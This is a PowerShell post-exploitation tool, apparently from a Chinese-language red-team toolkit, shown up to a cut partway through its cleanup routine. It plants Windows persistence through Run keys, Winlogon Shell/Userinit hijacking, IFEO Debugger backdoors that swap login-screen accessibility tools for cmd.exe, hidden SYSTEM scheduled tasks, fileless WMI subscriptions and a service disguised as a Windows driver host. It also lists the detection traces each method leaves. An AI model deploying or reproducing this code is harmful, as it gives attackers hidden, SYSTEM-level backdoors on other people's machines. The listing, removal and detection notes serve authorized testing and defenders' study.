<#
.SYNOPSIS
    win-persist.ps1 - Windows 持久化落地 / 列举 / 清理（默认 dry-run，加 -Execute 才动注册表与服务）

.DESCRIPTION
    对应作战卡：
      domains/post-exp-ops/persistence/PERSISTENCE-WIN-LINUX.md
        §1 Run/RunOnce（HKCU/HKLM/WOW6432Node 六位置）
        §3 Winlogon：Shell / Userinit
        §5 IFEO Debugger 劫持（sethc/utilman/osk/Magnify/Narrator/AtBroker/DisplaySwitch）
      domains/post-exp-ops/persistence/PERSISTENCE-WIN-KERNEL.md
        §1 自建服务（sc create / binPath）
        §4 计划任务（ONLOGON/ONSTART/ONIDLE/ONEVENT/DAILY + Hidden）
        §5 WMI 事件订阅（__EventFilter + CommandLineEventConsumer + __FilterToConsumerBinding）

    设计约束：
      * 默认 dry-run：只打印将要执行的注册表值 / 命令行，便于人工核对，不落任何东西。
      * 加 -Execute 才真写。
      * -List 只读，按 -Name 作为 tag 匹配所有落点（含 HKCU，不需要管理员）。
      * -Remove 按 -Name 作为 tag 清理；Winlogon 走植入时留下的原值备份，无备份则按默认值净化。
      * 每种植入前检查权限；需要管理员/SYSTEM 而当前不是时打印 WARN 并跳过该项。

.PARAMETER Method
    植入方法：Run | Winlogon | IFEO | Schtask | WMI | Service

.PARAMETER Payload
    落地载荷。Run/Winlogon/IFEO/Schtask/WMI/Service 均为可执行路径或完整命令行。
    含空格时脚本自动加引号（Run 值、binPath 均按此处理）。

.PARAMETER Name
    tag。默认 wdh。所有落点用同一个 tag 写入，-List / -Remove 靠它定位。

.PARAMETER Target
    按方法解释：
      IFEO     = 被劫持的辅助程序名，默认 sethc.exe
      Winlogon = Shell 或 Userinit，默认 Shell

.PARAMETER Trigger
    Schtask 触发器：OnLogon | OnStart | Daily | Idle | Event（默认 OnLogon）

.PARAMETER TaskTime
    Trigger=Daily 时的时刻，默认 03:17

.PARAMETER List
    只读枚举当前所有已植入项（按 tag 匹配）。

.PARAMETER Remove
    按 tag 清理。

.PARAMETER Execute
    真写。缺省为 dry-run。

.PARAMETER Hidden
    Schtask 用 XML 补 <Hidden>true</Hidden>，从任务计划程序默认视图消失。

.EXAMPLE
    .\win-persist.ps1 -Method Run -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name wdh
    .\win-persist.ps1 -Method Run -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name wdh -Execute
    .\win-persist.ps1 -Method Service -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name WinDriverHost -Execute
    .\win-persist.ps1 -Method IFEO -Target utilman.exe -Payload "C:\Windows\System32\cmd.exe" -Name wdh -Execute
    .\win-persist.ps1 -List -Name wdh
    .\win-persist.ps1 -Remove -Name wdh -Execute
#>

[CmdletBinding()]
param(
    [ValidateSet('Run','Winlogon','IFEO','Schtask','WMI','Service')]
    [string]$Method,

    [string]$Payload,

    [string]$Name = 'wdh',

    [string]$Target = '',

    [ValidateSet('OnLogon','OnStart','Daily','Idle','Event')]
    [string]$Trigger = 'OnLogon',

    [string]$TaskTime = '03:17',

    [switch]$List,

    [switch]$Remove,

    [switch]$Execute,

    [switch]$Hidden,

    [Alias('h')]
    [switch]$Help,

    [Parameter(ValueFromRemainingArguments = $true)]
    [string[]]$Rest
)

$ErrorActionPreference = 'Continue'

# 输出被重定向到管道/文件时切 UTF-8，避免中文在 GBK 控制台 + 管道组合下变乱码
try { if ([Console]::IsOutputRedirected) { [Console]::OutputEncoding = New-Object System.Text.UTF8Encoding $false } } catch { }

# ═════════════════════════════ 输出原语 ═════════════════════════════
function Write-Step { param([string]$m) Write-Host "[*] $m" -ForegroundColor Cyan }
function Write-Dry  { param([string]$m) Write-Host "[DRY] $m" -ForegroundColor DarkYellow }
function Write-Done { param([string]$m) Write-Host "[OK ] $m" -ForegroundColor Green }
function Write-Skip { param([string]$m) Write-Host "[--] $m" -ForegroundColor DarkGray }
function Write-Note { param([string]$m) Write-Host "[!!] $m" -ForegroundColor Yellow }

function Show-Help {
    Write-Host @'
win-persist.ps1 — Windows 持久化落地 / 列举 / 清理（默认 dry-run）

用法:
  .\win-persist.ps1 [-Method Run|Winlogon|IFEO|Schtask|WMI|Service] [-Payload "C:\path\to.exe"]
                    [-Name tag] [-Target <辅助程序名|Shell|Userinit>]
                    [-Trigger OnLogon|OnStart|Daily|Idle|Event] [-TaskTime 03:17] [-Hidden]
                    [-List] [-Remove] [-Execute] [-h|--help]

  -List      只读，列出按 tag 匹配的全部已植入项
  -Remove    按 tag 清理
  -Execute   真写；不加则只打印（默认 dry-run）
  -Hidden    仅 Schtask：XML 补 <Hidden>true</Hidden>
  -Target    IFEO=被劫持的辅助程序（默认 sethc.exe）；Winlogon=Shell|Userinit（默认 Shell）

示例:
  .\win-persist.ps1 -Method Run     -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name wdh -Execute
  .\win-persist.ps1 -Method Service -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name WinDriverHost -Execute
  .\win-persist.ps1 -Method IFEO    -Target utilman.exe -Payload "C:\Windows\System32\cmd.exe" -Name wdh -Execute
  .\win-persist.ps1 -Method Schtask -Payload "C:\ProgramData\Microsoft\DeviceSync\ds.exe" -Name DevSync -Trigger OnStart -Hidden -Execute
  .\win-persist.ps1 -Method WMI     -Payload "C:\ProgramData\Microsoft\DeviceSync\ds.exe" -Name DevSync -Execute
  .\win-persist.ps1 -Method Winlogon -Payload "C:\ProgramData\Microsoft\wdh.exe" -Name wdh -Execute
  .\win-persist.ps1 -List   -Name wdh
  .\win-persist.ps1 -Remove -Name wdh -Execute

落点速查:
  Run      HKCU|HKLM\Software\Microsoft\Windows\CurrentVersion\Run(Once)  + WOW6432Node 镜像
  Winlogon HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon -> Shell / Userinit
  IFEO     HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<target>\Debugger
  Schtask  \Microsoft\Windows\<Name>\<Name>Sync  （XML 文件落 C:\Windows\System32\Tasks\...）
  WMI      root\subscription: __EventFilter / CommandLineEventConsumer / __FilterToConsumerBinding
  Service  HKLM\SYSTEM\CurrentControlSet\Services\<Name>  (binPath)
'@
}

# ═════════════════════════════ 权限 ═════════════════════════════
$script:IsAdmin  = $false
$script:IsSystem = $false

function Test-Privilege {
    try {
        $id = [Security.Principal.WindowsIdentity]::GetCurrent()
        $script:IsSystem = ($id.User.Value -eq 'S-1-5-18')
        $pr = New-Object Security.Principal.WindowsPrincipal($id)
        $script:IsAdmin = $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    } catch {
        $script:IsAdmin = $false
        $script:IsSystem = $false
    }
}

function Get-PrivilegeLabel {
    if ($script:IsSystem) { return 'SYSTEM' }
    if ($script:IsAdmin)  { return 'Administrator(已提升)' }
    return '普通用户(未提升)'
}

function Assert-Admin {
    param([string]$Why)
    if ($script:IsAdmin -or $script:IsSystem) { return $true }
    Write-Note ("需要管理员/SYSTEM 才能写 $Why ；当前=" + (Get-PrivilegeLabel) + " —— 跳过。先 UAC 提升或 psexec -s -i 再跑。")
    return $false
}

# ═════════════════════════════ 执行封装 ═════════════════════════════
function Invoke-Action {
    param(
        [string]$Display,
        [scriptblock]$Action
    )
    if (-not $Execute) {
        Write-Dry $Display
        return $false
    }
    Write-Step "EXEC  $Display"
    try {
        & $Action
        Write-Done "OK    $Display"
        return $true
    } catch {
        Write-Note ("FAIL  " + $Display + "  -> " + $_.Exception.Message)
        return $false
    }
}

function Format-Value {
    param([string]$v)
    if ($v -match '\s' -and -not $v.StartsWith('"')) { return '"' + $v + '"' }
    return $v
}

# ═════════════════════════════ tag 匹配 ═════════════════════════════
function Test-TagMatch {
    param([string]$Text, [string]$Tag)
    if ([string]::IsNullOrEmpty($Text)) { return $false }
    return ($Text.ToLower().Contains($Tag.ToLower()))
}

# ═════════════════════════════ 落点：Run / RunOnce ═════════════════════════════
# 卡：PERSISTENCE-WIN-LINUX.md §1
# 原始命令（人工核对用）：
#   reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh.exe" /f
#   reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "WinUpdate" /t REG_SZ /d "!C:\ProgramData\Microsoft\DriverStore\wu.exe" /f
#   reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh.exe" /f
#   reg add "HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /t REG_SZ /d "C:\ProgramData\Microsoft\DriverStore\wdh32.exe" /f
#   reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDriverHost" /f
# 触发：explorer.exe 登录后枚举；RunOnce 跑完自删（! 同步 / * 失败即删）
$script:RunKeys = @(
    'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run',
    'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
    'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run',
    'HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
    'HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run',
    'HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce'
)

function Invoke-PersistRun {
    if ([string]::IsNullOrWhiteSpace($Payload)) { Write-Note '缺 -Payload'; return }

    $val = Format-Value $Payload
    Write-Step ("Run 落点：HKCU\...\Run 值名=" + $Name + "  数据=" + $val)

    Invoke-Action ('New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "' + $Name + '" -Value ' + $val + ' -PropertyType String -Force') {
        New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name $Name -Value $val -PropertyType String -Force | Out-Null
    } | Out-Null

    if ($script:IsAdmin -or $script:IsSystem) {
        Write-Step '已提升 → 追加机器级 HKLM\...\Run（64 位视图）'
        Invoke-Action ('New-ItemProperty -Path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "' + $Name + '" -Value ' + $val + ' -PropertyType String -Force') {
            New-ItemProperty -Path 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run' -Name $Name -Value $val -PropertyType String -Force | Out-Null
        } | Out-Null
    } else {
        Write-Skip '未提升：跳过 HKLM\...\Run 与 WOW6432Node（需 Administrators/SYSTEM）'
    }
    Write-Note '副作用：Sysmon EID 13 记 RegistryValueSet；4688 出现 explorer.exe -> 非 %SystemRoot% 子进程；Autoruns Logon 页可见。'
}

# ═════════════════════════════ 落点：Winlogon Shell / Userinit ═════════════════════════════
# 卡：PERSISTENCE-WIN-LINUX.md §3
# 原始命令（人工核对用）：
#   reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /t REG_SZ /d "C:\ProgramData\Microsoft\wdh.exe,explorer.exe" /f
#   reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "C:\Windows\system32\userinit.exe,C:\ProgramData\Microsoft\wdh.exe," /f
# 注意：Userinit 必须保留 userinit.exe 与末尾逗号，否则登录界面黑屏/卡死。
# 备份：%ProgramData%\<tag>-persist\winlogon.json（清理时按此还原原值）
function Get-WinlogonBackupPath {
    return (Join-Path $env:ProgramData ($Name + '-persist\winlogon.json'))
}

function Invoke-PersistWinlogon {
    if ([string]::IsNullOrWhiteSpace($Payload)) { Write-Note '缺 -Payload'; return }
    if (-not (Assert-Admin 'HKLM\...\Winlogon')) { return }

    $key = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
    $curShell = $null; $curUserinit = $null
    try { $curShell = (Get-ItemProperty -Path $key -Name Shell -ErrorAction Stop).Shell } catch { $curShell = 'explorer.exe' }
    try { $curUserinit = (Get-ItemProperty -Path $key -Name Userinit -ErrorAction Stop).Userinit } catch { $curUserinit = 'C:\Windows\system32\userinit.exe,' }

    $which = $Target
    if ([string]::IsNullOrWhiteSpace($which)) { $which = 'Shell' }
    if ($which -notin @('Shell','Userinit')) {
        Write-Note ('Winlogon 的 -Target 只能是 Shell 或 Userinit，当前=' + $which + '，按 Shell 处理')
        $which = 'Shell'
    }

    Write-Step ('Winlogon 当前值：Shell=' + $curShell + '  Userinit=' + $curUserinit)

    if ($which -eq 'Shell') {
        if (Test-TagMatch $curShell $Name) { Write-Skip 'Shell 已含 tag，跳过'; return }
        $new = (Format-Value $Payload) + ',explorer.exe'
        Invoke-Action ('Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name Shell -Value "' + $new + '"') {
            Set-ItemProperty -Path $key -Name Shell -Value $new -Type String
        } | Out-Null
    } else {
        if (Test-TagMatch $curUserinit $Name) { Write-Skip 'Userinit 已含 tag，跳过'; return }
        $base = $curUserinit
        if (-not $base.EndsWith(',')) { $base = $base + ',' }
        $new = $base + (Format-Value $Payload) + ','
        Invoke-Action ('Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name Userinit -Value "' + $new + '"') {
            Set-ItemProperty -Path $key -Name Userinit -Value $new -Type String
        } | Out-Null
    }

    $bk = Get-WinlogonBackupPath
    Invoke-Action ('write backup -> ' + $bk) {
        $d = Split-Path -Parent $bk
        if (-not (Test-Path $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }
        @{ Shell = $curShell; Userinit = $curUserinit; Tag = $Name; Time = (Get-Date).ToString('s') } |
            ConvertTo-Json | Set-Content -Path $bk -Encoding UTF8
    } | Out-Null

    Write-Note '触发：userinit.exe 每次交互式登录先跑 Userinit 列表再按 Shell 启动外壳；Shell 值排在前面的程序先执行。'
    Write-Note '副作用：Sysmon 12/13 记 Winlogon 键写；4688 出现 userinit.exe -> 非 shell 子进程；写错 Shell/Userinit 会导致登录黑屏。'
}

# ═════════════════════════════ 落点：IFEO Debugger ═════════════════════════════
# 卡：PERSISTENCE-WIN-LINUX.md §5
# 原始命令（人工核对用）：
#   reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"    /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
#   reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe"   /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
#   reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\osk.exe"       /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
#   reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Magnify.exe"   /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
#   reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\Narrator.exe"  /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
#   reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /f
# 触发：按需 —— 登录界面 Shift×5 / Win+U 等，系统以 SYSTEM 起目标程序，被 Debugger 重定向。活体后门，零常驻。
$script:IfeoTargets = @('sethc.exe','utilman.exe','osk.exe','Magnify.exe','Narrator.exe','AtBroker.exe','DisplaySwitch.exe')
$script:IfeoRoot    = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options'
$script:SpeRoot     = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit'

function Invoke-PersistIfeo {
    if ([string]::IsNullOrWhiteSpace($Payload)) { Write-Note '缺 -Payload'; return }
    if (-not (Assert-Admin 'HKLM\...\Image File Execution Options')) { return }

    $t = $Target
    if ([string]::IsNullOrWhiteSpace($t)) { $t = 'sethc.exe' }
    if ($t -notin $script:IfeoTargets) {
        Write-Note ('-Target=' + $t + ' 不在辅助程序白名单内，仍按给定名字写（系统辅助程序不该有 Debugger 值）')
    }

    $k = Join-Path $script:IfeoRoot $t
    Write-Step ('IFEO 落点：' + $k + ' -> Debugger')

    Invoke-Action ('reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\' + $t + '" /v Debugger /t REG_SZ /d "' + $Payload + '" /f') {
        if (-not (Test-Path $k)) { New-Item -Path $k -Force | Out-Null }
        New-ItemProperty -Path $k -Name Debugger -Value $Payload -PropertyType String -Force | Out-Null
    } | Out-Null

    Write-Note ('触发：登录界面按热键（sethc=Shift×5, utilman=Win+U, osk=Win+Ctrl+Enter）→ 以 SYSTEM 上下文起 ' + $t + ' → 被重定向到 ' + $Payload)
    Write-Note '副作用：Sysmon 12/13 TargetObject 含 Image File Execution Options 即命中；系统辅助程序在 IFEO 下出现任何值都是高危规则。'
}

# ═════════════════════════════ 落点：计划任务 ═════════════════════════════
# 卡：PERSISTENCE-WIN-KERNEL.md §4
# 原始命令（人工核对用）：
#   schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevSync" /tr "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f
#   schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevBoot" /tr "..." /sc ONSTART  /delay 0000:30 /ru SYSTEM /rl HIGHEST /f
#   schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevIdle" /tr "..." /sc ONIDLE /i 10 /ru SYSTEM /rl HIGHEST /f
#   schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevEvt"  /tr "..." /sc ONEVENT /ec System /mo "*[System[EventID=7045]]" /ru SYSTEM /rl HIGHEST /f
#   schtasks /create /tn "\Microsoft\Windows\DeviceSync\DevDaily" /tr "..." /sc DAILY /st 03:17 /ru SYSTEM /rl HIGHEST /f
#   schtasks /delete /tn "\Microsoft\Windows\DeviceSync\DevSync" /f
# 隐藏：导出 XML，<Settings><Hidden>true</Hidden></Settings>，再 /create /xml 重建。
function Get-TaskFullName { return ('\Microsoft\Windows\' + $Name + '\' + $Name + 'Sync') }

function Invoke-PersistSchtask {
    if ([string]::IsNullOrWhiteSpace($Payload)) { Write-Note '缺 -Payload'; return }
    if (-not (Assert-Admin 'schtasks /ru SYSTEM /rl HIGHEST')) { return }

    $tn = Get-TaskFullName
    $targs = @('/create', '/tn', $tn, '/tr', (Format-Value $Payload))
    switch ($Trigger) {
        'OnLogon' { $targs += @('/sc','ONLOGON') }
        'OnStart' { $targs += @('/sc','ONSTART','/delay','0000:30') }
        'Idle'    { $targs += @('/sc','ONIDLE','/i','10') }
        'Event'   { $targs += @('/sc','ONEVENT','/ec','System','/mo','*[System[EventID=7045]]') }
        'Daily'   { $targs += @('/sc','DAILY','/st',$TaskTime) }
    }
    $targs += @('/ru','SYSTEM','/rl','HIGHEST','/f')

    Write-Step ('Schtask 落点：' + $tn + '  触发器=' + $Trigger)
    Invoke-Action ('schtasks.exe ' + ($targs -join ' ')) { & schtasks.exe @targs | Out-Null } | Out-Null

    if ($Hidden) {
        $tmp  = Join-Path $env:TEMP ('persist-' + $Name + '.xml')
        $tmp2 = Join-Path $env:TEMP ('persist-' + $Name + '-h.xml')
        Invoke-Action ('export XML -> set <Hidden>true</Hidden> -> re-create: ' + $tn) {
            & schtasks.exe /query /tn $tn /xml | Set-Content -Path $tmp -Encoding UTF8
            $xml = [xml](Get-Content -Path $tmp -Raw)
            $node = $xml.Task.Settings.SelectSingleNode('Hidden')
            if ($null -eq $node) {
                $node = $xml.CreateElement('Hidden')
                $xml.Task.Settings.AppendChild($node) | Out-Null
            }
            $node.InnerText = 'true'
            $xml.Save($tmp2)
            & schtasks.exe /create /tn $tn /xml $tmp2 /f | Out-Null
            Remove-Item $tmp, $tmp2 -Force -ErrorAction SilentlyContinue
        } | Out-Null
    }

    Write-Note '副作用：Security 4698（创建）/4720 无关；TaskScheduler 106/200/201；Sysmon 11 在 C:\Windows\System32\Tasks\ 下留任务 XML；Tree 键 HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree。'
}

# ═════════════════════════════ 落点：WMI 事件订阅 ═════════════════════════════
# 卡：PERSISTENCE-WIN-KERNEL.md §5
# 原始命令（人工核对用）：
#   $f = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name="WinDeviceSyncFilter";EventNamespace="root\cimv2";QueryLanguage="WQL";Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
#   $c = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name="WinDeviceSyncConsumer";CommandLineTemplate="cmd.exe /c start /min C:\ProgramData\Microsoft\DeviceSync\ds.exe"}
#   Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$f;Consumer=$c}
#   清理顺序必须 Binding -> Consumer -> Filter
# 无文件、不占服务表/任务表，由 WmiPrvSE.exe 执行。
function Get-WmiFilterName   { return ($Name + '-F') }
function Get-WmiConsumerName { return ($Name + '-C') }

function Invoke-PersistWmi {
    if ([string]::IsNullOrWhiteSpace($Payload)) { Write-Note '缺 -Payload'; return }
    if (-not (Assert-Admin 'root\subscription')) { return }

    $ns  = 'root/subscription'
    $fn  = Get-WmiFilterName
    $cn  = Get-WmiConsumerName
    $cmd = 'cmd.exe /c start /min ' + (Format-Value $Payload)

    Write-Step ('WMI 落点：' + $ns + '  Filter=' + $fn + '  Consumer=' + $cn)

    Invoke-Action ('Set-WmiInstance -Class __EventFilter -Name "' + $fn + '"') {
        $q = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
        $null = Set-WmiInstance -Namespace $ns -Class __EventFilter -Arguments @{
            Name = $fn; EventNamespace = 'root/cimv2'; QueryLanguage = 'WQL'; Query = $q
        }
    } | Out-Null

    Invoke-Action ('Set-WmiInstance -Class CommandLineEventConsumer -Name "' + $cn + '" -CommandLineTemplate "' + $cmd + '"') {
        $null = Set-WmiInstance -Namespace $ns -Class CommandLineEventConsumer -Arguments @{
            Name = $cn; CommandLineTemplate = $cmd
        }
    } | Out-Null

    Invoke-Action 'Set-WmiInstance -Class __FilterToConsumerBinding（这一步才生效）' {
        $f = Get-WmiObject -Namespace $ns -Class __EventFilter | Where-Object { $_.Name -eq $fn } | Select-Object -First 1
        $c = Get-WmiObject -Namespace $ns -Class CommandLineEventConsumer | Where-Object { $_.Name -eq $cn } | Select-Object -First 1
        if ($null -eq $f -or $null -eq $c) { throw 'filter/consumer 未创建成功，binding 跳过' }
        $null = Set-WmiInstance -Namespace $ns -Class __FilterToConsumerBinding -Arguments @{ Filter = $f; Consumer = $c }
    } | Out-Null

    Write-Note '副作用：Sysmon 19/20/21（需开 WmiEvent）；wbem\Repository\OBJECTS.DATA mtime 变化；5857/5860/5861（WMI-Activity）；WmiPrvSE.exe -> cmd.exe 父子链异常。'
}

# ═════════════════════════════ 落点：自建服务 ═════════════════════════════
# 卡：PERSISTENCE-WIN-KERNEL.md §1（形态 A：独立 exe）
# 原始命令（人工核对用）：
#   sc create <Name> binPath= "<payload>" type= own start= delayed-auto error= normal DisplayName= "<Name> Driver Host" obj= "LocalSystem" password= ""
#   sc failure <Name> reset= 86400 actions= restart/60000/restart/120000/restart/300000
#   sc description <Name> "Provides driver deployment and device metadata refresh for Windows."
#   sc start <Name> & sc qc <Name>
#   sc stop <Name> & sc delete <Name>
#   reg delete "HKLM\SYSTEM\CurrentControlSet\Services\<Name>" /f
# 注意：sc 的 = 后必须有空格，否则报 "The specified service does not exist"。
function Invoke-PersistService {
    if ([string]::IsNullOrWhiteSpace($Payload)) { Write-Note '缺 -Payload'; return }
    if (-not (Assert-Admin 'sc create（SC_MANAGER_CREATE_SERVICE）')) { return }

    $bin = Format-Value $Payload
    Write-Step ('Service 落点：HKLM\SYSTEM\CurrentControlSet\Services\' + $Name + '  binPath=' + $bin)

    Invoke-Action ('sc.exe create ' + $Name + ' binPath= "' + $Payload + '" type= own start= delayed-auto error= normal DisplayName= "' + $Name + ' Driver Host" obj= "LocalSystem" password= ""') {
        & sc.exe create $Name "binPath= $bin" "type= own" "start= delayed-auto" "error= normal" "DisplayName= $Name Driver Host" 'obj= LocalSystem' 'password= ' | Out-Null
    } | Out-Null

    Invoke-Action ('sc.exe failure ' + $Name + ' reset= 86400 actions= restart/60000/restart/120000/restart/300000') {
        & sc.exe failure $Name 'reset= 86400' 'actions= restart/60000/restart/120000/restart/300000' | Out-Null
    } | Out-Null

    Invoke-Action ('sc.exe description ' + $Name + ' "Provides driver deployment and device metadata refresh for Windows."') {
        & sc.exe description $Name 'Provides driver deployment and device metadata refresh for Windows.' | Out-Null
    } | Out-Null

    Write-Skip '先 start= demanded 验证再改 auto（避免配置错导致自愈重启循环，直接把暴露面拉满）：sc config <Name> start= auto'
    Write-Note '副作用：System 7045 / Security 4697（创建服务）；Sysmon 12/13 Services\*；services.exe 子进程 = 服务 exe。'
}

# ═════════════════════════════ LIST ═════════════════════════════
function Invoke-ListAll {
    Write-Step ('列举 tag=' + $Name + ' 的所有落点；当前权限=' + (Get-PrivilegeLabel))
    $found = 0

    Write-Host '--- Run / RunOnce ---' -ForegroundColor Cyan
    foreach ($k in $script:RunKeys) {
        try {
            $p = Get-ItemProperty -Path $k -ErrorAction Stop
            foreach ($prop in $p.PSObject.Properties) {
                if ($prop.Name -like 'PS*') { continue }
                if (Test-TagMatch $prop.Name $Name) {
                    Write-Host ('  [HIT] ' + $k + '  ' + $prop.Name + ' = ' + $prop.Value) -ForegroundColor Red
                    $found++
                }
            }
        } catch {
            Write-Skip ('  ' + $k + ' 不可读')
        }
    }

    Write-Host '--- Winlogon ---' -ForegroundColor Cyan
    $wk = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
    foreach ($vn in @('Shell','Userinit')) {
        try {
            $v = (Get-ItemProperty -Path $wk -Name $vn -ErrorAction Stop).$vn
            $mark = ''
            if (Test-TagMatch $v $Name) { $mark = '  <== tag 命中'; $found++ }
            Write-Host ('  ' + $vn + ' = ' + $v + $mark)
        } catch { Write-Skip ('  ' + $vn + ' 不可读（需管理员）') }
    }
    $bk = Get-WinlogonBackupPath
    if (Test-Path $bk) { Write-Host ('  [HIT] 植入备份存在：' + $bk) -ForegroundColor Red; $found++ }

    Write-Host '--- IFEO / SilentProcessExit ---' -ForegroundColor Cyan
    foreach ($t in $script:IfeoTargets) {
        $k = Join-Path $script:IfeoRoot $t
        try {
            $d = (Get-ItemProperty -Path $k -Name Debugger -ErrorAction Stop).Debugger
            $mark = ''
            if (Test-TagMatch $d $Name) { $mark = '  <== tag 命中'; $found++ }
            Write-Host ('  [IFEO] ' + $t + '  Debugger = ' + $d + $mark) -ForegroundColor Red
        } catch { }
        $k2 = Join-Path $script:SpeRoot $t
        try {
            $m = (Get-ItemProperty -Path $k2 -Name MonitorProcess -ErrorAction Stop).MonitorProcess
            if ($m) { Write-Host ('  [SPE ] ' + $t + '  MonitorProcess = ' + $m); $found++ }
        } catch { }
    }

    Write-Host '--- Scheduled Tasks ---' -ForegroundColor Cyan
    try {
        $csv = & schtasks.exe /query /fo csv /nh 2>$null
        foreach ($line in $csv) {
            if ([string]::IsNullOrWhiteSpace($line)) { continue }
            if (Test-TagMatch $line $Name) {
                Write-Host ('  [HIT] ' + $line) -ForegroundColor Red
                $found++
            }
        }
    } catch { Write-Skip '  schtasks /query 不可用' }

    Write-Host '--- WMI subscription ---' -ForegroundColor Cyan
    foreach ($cls in @('__EventFilter','CommandLineEventConsumer','__FilterToConsumerBinding')) {
        try {
            $objs = Get-WmiObject -Namespace 'root/subscription' -Class $cls -ErrorAction Stop
            foreach ($o in $objs) {
                $nm = $o.Name
                if ([string]::IsNullOrEmpty($nm)) { continue }
                if (Test-TagMatch $nm $Name) {
                    Write-Host ('  [HIT] ' + $cls + '  ' + $nm) -ForegroundColor Red
                    $found++
                }
            }
        } catch { Write-Skip ('  ' + $cls + ' 不可读（需管理员）') }
    }

    Write-Host '--- Services ---' -ForegroundColor Cyan
    try {
        $svcs = Get-Service | Where-Object { $_.Name -like ('*' + $Name + '*') -or $_.DisplayName -like ('*' + $Name + '*') }
        foreach ($s in $svcs) {
            Write-Host ('  [HIT] ' + $s.Status + '  ' + $s.Name + '  ' + $s.DisplayName) -ForegroundColor Red
            $found++
        }
    } catch { Write-Skip '  Get-Service 失败' }

    if ($found -eq 0) { Write-Done '未发现 tag 匹配项' } else { Write-Note ('命中 ' + $found + ' 项') }
}

# ═════════════════════════════ REMOVE ═════════════════════════════
function Invoke-RemoveAll {
    Write-Step ('清理 tag=' + $Name + ' ；当前权限=' + (Get-PrivilegeLabel))

    Write-Host '--- Run / RunOnce ---' -ForegroundColor Cyan
    foreach ($k in $script:RunKeys) {
        try {
            $p = Get-ItemProperty -Path $k -ErrorAction Stop
            foreach ($prop in $p.PSObject.Properties) {
                if ($prop.Name -like 'PS*') { continue }
                if (Test-TagMatch $prop.Name $Name) {
                    $pn = $prop.Name
                    Invoke-Action ('Remove-ItemProperty -Path "' + $k + '" -Name "' + $pn + '" -Force') {
                        Remove-ItemProperty -Path $k -Name $pn -Force -ErrorAction Stop
                    } | Out-Null
                }
            }
        } catch { Write-Skip ('  ' + $k + ' 不可读/不可写') }
    }

    Write-Host '--- Winlogon ---' -ForegroundColor Cyan
